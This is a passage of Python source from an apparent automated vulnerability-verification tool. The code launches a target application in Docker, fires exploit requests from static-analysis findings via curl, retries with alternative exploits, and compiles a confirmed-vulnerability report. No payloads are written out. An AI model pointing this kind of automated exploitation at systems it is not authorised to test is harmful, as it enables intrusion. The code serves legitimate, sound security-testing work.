                f"5. Payload: {finding.exploit_payload[:100] if finding.exploit_payload else 'N/A'}",
                f"6. Check response for exploitation indicators",
            ]

    async def _launch_target(self):
        """Launch the target application in Docker."""
        try:
            self.target_info = await self.docker_manager.launch_known_target(self.target_name)
            logger.info(f"Target launched: {self.target_info.container_name} at port {self.target_info.port}")
        except Exception as e:
            logger.error(f"Failed to launch target: {e}")
            # Try from source as fallback
            if self.repo_path.exists():
                logger.info("Trying to launch from source...")
                try:
                    self.target_info = await self.docker_manager.launch_from_source(
                        repo_path=self.repo_path,
                        language="nodejs",
                        port=3000,
                    )
                except Exception as fallback_error:
                    logger.error(f"Failed to launch target from source: {fallback_error}")
                    self.target_info = None

    async def _exploit_targets(self):
        """Test ALL exploits against the live target."""
        if not self.target_info:
            logger.warning("No target to exploit")
            return

        # Cache identical HTTP attempts so repeated endpoints are only hit once
        exploit_cache: dict[tuple, dict] = {}

        def run_curl(vuln_id: str, method: str, endpoint: str, payload: str, headers: dict) -> dict:
            key = (
                vuln_id,
                (method or "GET").upper(),
                endpoint,
                payload or "",
                json.dumps(headers or {}, sort_keys=True),
            )
            if key not in exploit_cache:
                exploit_cache[key] = self.docker_manager.execute_curl_exploit(
                    target=self.target_info,
                    vuln_id=vuln_id,
                    payload=payload,
                    method=method,
                    path=endpoint,
                    extra_headers=headers or {},
                )
            return exploit_cache[key]

        # Test ALL findings, not just TEST_PENDING
        for finding in self.findings:
            finding.status = FindingStatus.TESTING
            logger.info(f"[EXPLOIT] Testing {finding.vuln_id} at {finding.exploit_endpoint}")
            
            try:
                # Execute the exploit using curl
                response = run_curl(
                    finding.vuln_id,
                    finding.exploit_method,
                    finding.exploit_endpoint,
                    finding.exploit_payload,
                    finding.exploit_headers,
                )
                
                finding.test_response = {
                    "status_code": response.get("status_code", 0),
                    "body_preview": response.get("body", "")[:500],
                    "url": response.get("url", ""),
                }
                
                # Analyze the response
                analysis = response.get("analysis", {})
                if analysis.get("exploited"):
                    finding.status = FindingStatus.CONFIRMED
                    finding.confidence = analysis.get("confidence", 0.5)
                    finding.exploitation_evidence = analysis.get("evidence", [])
                    logger.info(f"[CONFIRMED] {finding.vuln_id} - {analysis.get('evidence', [])}")
                else:
                    # Try alternative exploits
                    exploit_config = generate_exploit_for_vuln(
                        finding.vuln_id,
                        finding.vuln_name,
                        finding.vulnerable_code,
                        file_path=finding.file_path,
                        function_name=finding.function_name,
                    )
                    alt_exploits = exploit_config.get("alt_exploits", [])
                    
                    confirmed_via_alt = False
                    for alt in alt_exploits:
                        alt_response = run_curl(
                            finding.vuln_id,
                            alt.get("method", "GET"),
                            alt.get("endpoint", "/"),
                            alt.get("payload", ""),
                            alt.get("headers", {}),
                        )
                        alt_analysis = alt_response.get("analysis", {})
                        if alt_analysis.get("exploited"):
                            finding.status = FindingStatus.CONFIRMED
                            finding.confidence = alt_analysis.get("confidence", 0.5)
                            finding.exploitation_evidence = alt_analysis.get("evidence", [])
                            finding.exploit_endpoint = alt.get("endpoint", "")
                            finding.exploit_method = alt.get("method", "")
                            finding.exploit_payload = alt.get("payload", "")
                            finding.test_response = {
                                "status_code": alt_response.get("status_code", 0),
                                "body_preview": alt_response.get("body", "")[:500],
                                "url": alt_response.get("url", ""),
                            }
                            confirmed_via_alt = True
                            logger.info(f"[CONFIRMED via alt] {finding.vuln_id} - {alt.get('description', '')}")
                            break
                    
                    if not confirmed_via_alt:
                        finding.status = FindingStatus.NOT_EXPLOITABLE
                        finding.confidence = 0.2
                        finding.exploitation_evidence = ["No exploitation indicators found in response"]
                        
            except Exception as e:
                finding.status = FindingStatus.ERROR
                finding.exploitation_evidence = [f"Error: {str(e)}"]
                logger.error(f"[ERROR] {finding.vuln_id}: {e}")

    def _generate_report(self, duration: float) -> IntegratedTestReport:
        """Generate the final test report."""
        confirmed = [f for f in self.findings if f.status == FindingStatus.CONFIRMED]
        not_exploitable = [f for f in self.findings if f.status == FindingStatus.NOT_EXPLOITABLE]
        errors = [f for f in self.findings if f.status == FindingStatus.ERROR]
        
        # Severity summary
        severity_summary = {}
        for f in self.findings:
            sev = f.severity.lower()
            if sev not in severity_summary:
                severity_summary[sev] = {"total": 0, "confirmed": 0}
            severity_summary[sev]["total"] += 1
            if f.status == FindingStatus.CONFIRMED:
                severity_summary[sev]["confirmed"] += 1
        
        report = IntegratedTestReport(
            investigation_id=self.context.investigation_id,
            target_name=self.target_name,
            target_url=f"http://{self.target_info.host}:{self.target_info.port}" if self.target_info else "N/A",
            container_name=self.target_info.container_name if self.target_info else "N/A",
            started_at=datetime.utcnow().isoformat(),
            completed_at=datetime.utcnow().isoformat(),
            duration_seconds=duration,
            total_findings=len(self.findings),
            static_findings=len([f for f in self.findings if f.status == FindingStatus.STATIC_ONLY]),
            confirmed_vulnerabilities=len(confirmed),
            not_exploitable=len(not_exploitable),
            errors=len(errors),
            findings=self.findings,
            severity_summary=severity_summary,
            container_logs=self.target_info.logs if self.target_info else [],
        )
        
        return report